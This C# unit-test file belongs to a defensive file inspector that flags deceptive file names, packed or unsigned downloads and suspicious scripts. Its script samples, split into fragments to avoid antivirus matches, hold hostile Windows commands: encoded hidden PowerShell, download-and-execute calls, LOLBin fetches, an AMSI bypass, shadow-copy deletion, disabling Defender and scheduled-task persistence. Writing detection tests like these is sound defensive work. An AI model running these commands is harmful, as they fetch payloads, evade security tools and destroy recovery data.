using System.Text;
using Barra.Core;

namespace Barra.Tests;

/// <summary>
/// Every sample here is synthetic and inert. Script samples are assembled from fragments at run time so that
/// neither this source file nor the compiled test assembly contains a contiguous string that an antivirus
/// product would treat as a real script.
/// </summary>
public sealed class InspectorTests
{
    private static readonly IReadOnlySet<string> None = new HashSet<string>();
    private static readonly byte[] Text = "0xBARRA synthetic sample"u8.ToArray();

    [Theory]
    [InlineData("setup.EXE", FileKind.Executable)]
    [InlineData("evil.exe . ", FileKind.Executable)]
    [InlineData("run.ps1", FileKind.Script)]
    [InlineData("open.lnk", FileKind.Shortcut)]
    [InlineData("app.msi", FileKind.Installer)]
    [InlineData("disk.iso", FileKind.Container)]
    [InlineData("notes.txt", FileKind.None)]
    [InlineData("archive", FileKind.None)]
    public void ExtensionSelectsTheKind(string name, FileKind kind) => Assert.Equal(kind, FileInspector.KindOf(name));

    [Fact]
    public void OrdinaryProgramWithNoOtherEvidenceIsClean()
    {
        bool asked = false;
        var verdict = FileInspector.Inspect(new("tool.exe", Program()), None, None, () => { asked = true; return SignatureState.Unsigned; });
        Assert.Equal(("clean", 0), (verdict.Level, verdict.Score));
        Assert.False(asked, "The signature is only checked when its answer can change the score.");
    }

    [Fact]
    public void ProgramHiddenBehindADocumentNameIsBlocked()
    {
        var verdict = FileInspector.Inspect(new("photo.jpg", Program()), None, None);
        Assert.Equal("block", verdict.Level);
        Assert.Equal(FileKind.Executable, verdict.Kind);
        Assert.Contains(verdict.Findings, f => f.Code == "masquerade");
        Assert.Equal("clean", FileInspector.Inspect(new("photo.jpg", Text), None, None).Level);
    }

    [Theory]
    [InlineData("invoice.pdf.exe", "double-extension", "suspicious")]
    [InlineData("report.docx.lnk", "double-extension", "clean")]
    [InlineData("annual\u202Efdp.exe", "bidi-override", "block")]
    [InlineData("invoice.pdf                                .exe", "padded-extension", "block")]
    public void DeceptiveNamesAreScored(string name, string code, string level)
    {
        var verdict = FileInspector.Inspect(new(name, Text), None, None);
        Assert.Contains(verdict.Findings, f => f.Code == code);
        Assert.Equal(level, verdict.Level);
    }

    [Theory]
    [InlineData("index.min.js")]
    [InlineData("setup-1.2.3.exe")]
    [InlineData("my.tool.ps1")]
    public void OrdinaryMultiPartNamesAreNotDeceptive(string name) =>
        Assert.Empty(FileInspector.Inspect(new(name, Text), None, None).Findings);

    [Theory]
    [InlineData(SignatureState.Unsigned, "suspicious", 40)]
    [InlineData(SignatureState.Untrusted, "suspicious", 40)]
    [InlineData(SignatureState.Trusted, "clean", 0)]
    [InlineData(SignatureState.Invalid, "block", 100)]
    public void DownloadedProgramDependsOnItsSignature(SignatureState state, string level, int score)
    {
        var verdict = FileInspector.Inspect(new("tool.exe", Program(), ZoneId: 3), None, None, () => state);
        Assert.Equal((level, score), (verdict.Level, verdict.Score));
    }

    [Fact]
    public void PackerSectionAddsToADownload()
    {
        var packed = Program("UPX0", "UPX1");
        Assert.Equal(60, FileInspector.Inspect(new("tool.exe", packed, ZoneId: 3), None, None, () => SignatureState.Unsigned).Score);
        Assert.Equal(20, FileInspector.Inspect(new("tool.exe", packed), None, None, () => SignatureState.Unsigned).Score);
        Assert.Equal(0, FileInspector.Inspect(new("tool.exe", packed), None, None, () => SignatureState.Trusted).Score);
    }

    [Fact]
    public void SignedFeedHashBlocksAndWinsOverTheAllowlist()
    {
        var hash = new string('a', 64);
        var listed = new HashSet<string> { hash };
        var blocked = FileInspector.Inspect(new("tool.exe", Program(), hash), listed, listed);
        Assert.Equal(("block", 100, "feed-hash"), (blocked.Level, blocked.Score, Assert.Single(blocked.Findings).Code));

        var allowed = FileInspector.Inspect(new("invoice.pdf.exe", Text, hash), None, listed);
        Assert.Equal(("clean", "allowlisted"), (allowed.Level, Assert.Single(allowed.Findings).Code));
    }

    public static TheoryData<string, string> ScriptSamples => new()
    {
        { Join("power", "shell -NoP -W Hidden -e", "nc ", new string('Q', 40)), "encoded-command" },
        { Join("power", "shell -NoP -W Hidden -e", "nc ", new string('Q', 40)), "stealth-launch" },
        { Join("po^wer^sh", "ell -e^nc ", new string('Q', 40)), "encoded-command" },
        { Join("I", "EX (New-Object Net.Web", "Client).Downl", "oadString('http://example.invalid/a')"), "download-execute" },
        { Join("$c = New-Object Net.Web", "Client; $c.'Downl'+'oad", "String'('http://example.invalid/a') | i", "ex"), "download-execute" },
        { Join("msh", "ta http://example.invalid/a.hta"), "lolbin-proxy" },
        { Join("cert", "util -urlcache -split -f http://example.invalid/x x.exe"), "lolbin-proxy" },
        { Join("regs", "vr32 /s /n /u /i:http://example.invalid/x.sct scr", "obj.dll"), "lolbin-proxy" },
        { Join("[Ref].Assembly.GetType('System.Management.Automation.Am", "si", "Ut", "ils')"), "amsi-tamper" },
        { Join("vss", "admin delete sha", "dows /all /quiet"), "recovery-tamper" },
        { Join("Set-MpPref", "erence -DisableRealtime", "Monitoring $true"), "defender-tamper" },
        { Join("wm", "ic process call cre", "ate calc.exe"), "remote-exec" },
        { Join("sch", "tasks /cre", "ate /tn updater /tr c:\\x.exe /sc onlogon"), "persistence" }
    };

    [Theory]
    [MemberData(nameof(ScriptSamples))]
    public void ScriptPatternsAreRecognized(string script, string code)
    {
        foreach (var encoding in new[] { Encoding.UTF8, Encoding.Unicode })
        {
            var verdict = FileInspector.Inspect(new("job.ps1", encoding.GetBytes(script)), None, None);
            Assert.Contains(verdict.Findings, f => f.Code == code);
        }
    }

    [Theory]
    [InlineData("@echo off\r\nping -n 1 -w 1 127.0.0.1\r\ncopy a.txt b.txt\r\n", 0)]
    [InlineData("powershell -ExecutionPolicy Bypass -File build.ps1", 15)]
    [InlineData("Invoke-WebRequest https://example.invalid/data.json -OutFile data.json", 15)]
    public void OrdinaryAdministrationStaysClean(string script, int score)
    {
        var verdict = FileInspector.Inspect(new("build.cmd", Encoding.UTF8.GetBytes(script)), None, None);
        Assert.Equal(("clean", score), (verdict.Level, verdict.Score));
    }

    [Fact]
    public void ShortcutToAnInterpreterNeedsMoreEvidenceToBlock()
    {
        var shortcut = new byte[] { 0x4C, 0, 0, 0, 1, 0x14, 2, 0 }.Concat(Encoding.Unicode.GetBytes(@"C:\Windows\System32\cmd.exe")).ToArray();
        var local = FileInspector.Inspect(new("Console.lnk", shortcut), None, None);
        Assert.Equal(("clean", 30), (local.Level, local.Score));
        Assert.Equal("block", FileInspector.Inspect(new("Console.lnk", shortcut, ZoneId: 3), None, None).Level);
        Assert.Equal("suspicious", FileInspector.Inspect(new("Console.lnk", shortcut, Startup: true), None, None).Level);
    }

    [Fact]
    public void InternetShortcutToAFileIsSuspicious()
    {
        var content = Encoding.ASCII.GetBytes("[InternetShortcut]\r\nURL=file://server.invalid/share/update.hta\r\n");
        var verdict = FileInspector.Inspect(new("Statement.url", content), None, None);
        Assert.Equal("suspicious", verdict.Level);
        Assert.Contains(verdict.Findings, f => f.Code == "shortcut-remote-target");
    }

    [Fact]
    public void StartupFolderAddsToAScript()
    {
        var verdict = FileInspector.Inspect(new("update.vbs", Text, Startup: true), None, None);
        Assert.Equal(30, verdict.Score);
        Assert.Contains(verdict.Findings, f => f.Code == "startup-persistence");
    }

    [Theory]
    [InlineData("block", "off", "strict", ShieldAction.None)]
    [InlineData("clean", "enforce", "strict", ShieldAction.None)]
    [InlineData("block", "audit", "strict", ShieldAction.Record)]
    [InlineData("block", "enforce", "basic", ShieldAction.Record)]
    [InlineData("suspicious", "enforce", "balanced", ShieldAction.Record)]
    [InlineData("block", "enforce", "balanced", ShieldAction.Quarantine)]
    [InlineData("suspicious", "enforce", "strict", ShieldAction.Quarantine)]
    public void ModeAndProfileDecideTheAction(string level, string mode, string profile, ShieldAction action)
    {
        var verdict = new Verdict(level, 0, FileKind.Executable, []);
        Assert.Equal(action, ShieldPolicy.Decide(verdict, mode, profile));
    }

    /// <summary>A minimal header that parses as a Windows program. It contains no code.</summary>
    internal static byte[] Program(params string[] sections)
    {
        var image = new byte[0x40 + 24 + sections.Length * 40 + 64];
        image[0] = (byte)'M';
        image[1] = (byte)'Z';
        image[0x3C] = 0x40;
        "PE\0\0"u8.CopyTo(image.AsSpan(0x40));
        image[0x44] = 0x64;
        image[0x45] = 0x86;
        image[0x46] = (byte)sections.Length;
        for (int i = 0; i < sections.Length; i++)
            Encoding.ASCII.GetBytes(sections[i]).CopyTo(image, 0x40 + 24 + i * 40);
        return image;
    }

    private static string Join(params string[] fragments) => string.Concat(fragments);
}
